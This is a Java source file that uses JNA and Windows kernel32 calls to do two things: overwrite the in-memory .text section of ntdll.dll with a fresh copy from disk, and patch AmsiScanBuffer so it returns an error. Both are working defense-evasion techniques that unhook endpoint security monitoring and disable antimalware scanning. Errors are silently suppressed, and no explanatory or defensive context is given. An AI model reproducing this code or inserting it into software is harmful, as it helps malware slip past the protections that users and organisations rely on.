package app;

import com.sun.jna.*;
import com.sun.jna.ptr.*;
import java.nio.file.*;

public class Patch {

    private interface K extends com.sun.jna.win32.StdCallLibrary {
        K I = Native.load("kernel32", K.class);
        Pointer GetModuleHandleA(String name);
        Pointer GetProcAddress(Pointer mod, String name);
        Pointer LoadLibraryA(String name);
        boolean VirtualProtect(Pointer addr, int size, int prot, IntByReference old);
    }

    public static void ntdll() {
        try {
            byte[] raw = Files.readAllBytes(
                    Path.of(System.getenv("WINDIR"), "System32", "ntdll.dll"));
            int pe = i32(raw, 0x3C);
            int nSec = i16(raw, pe + 6);
            int secOff = pe + 24 + i16(raw, pe + 20);
            for (int i = 0; i < nSec; i++) {
                int s = secOff + i * 40;
                if (raw[s] == '.' && raw[s + 1] == 't' && raw[s + 2] == 'e'
                        && raw[s + 3] == 'x' && raw[s + 4] == 't') {
                    int vSz = i32(raw, s + 8);
                    int vAddr = i32(raw, s + 12);
                    int rOff = i32(raw, s + 20);
                    Pointer base = K.I.GetModuleHandleA("ntdll.dll");
                    Pointer txt = base.share(vAddr);
                    IntByReference old = new IntByReference();
                    K.I.VirtualProtect(txt, vSz, 0x40, old);
                    txt.write(0, raw, rOff, vSz);
                    K.I.VirtualProtect(txt, vSz, old.getValue(), new IntByReference());
                    break;
                }
            }
        } catch (Exception e) { }
    }

    public static void amsi() {
        try {
            Pointer mod = K.I.LoadLibraryA("amsi.dll");
            if (mod == null) return;
            Pointer fn = K.I.GetProcAddress(mod, "AmsiScanBuffer");
            if (fn == null) return;
            IntByReference old = new IntByReference();
            K.I.VirtualProtect(fn, 6, 0x40, old);
            fn.write(0, new byte[]{(byte) 0xB8, 0x57, 0x00, 0x07, (byte) 0x80, (byte) 0xC3}, 0, 6);
            K.I.VirtualProtect(fn, 6, old.getValue(), new IntByReference());
        } catch (Exception e) { }
    }

    private static int i32(byte[] b, int o) {
        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8)
                | ((b[o + 2] & 0xff) << 16) | ((b[o + 3] & 0xff) << 24);
    }

    private static int i16(byte[] b, int o) {
        return (b[o] & 0xff) | ((b[o + 1] & 0xff) << 8);
    }
}
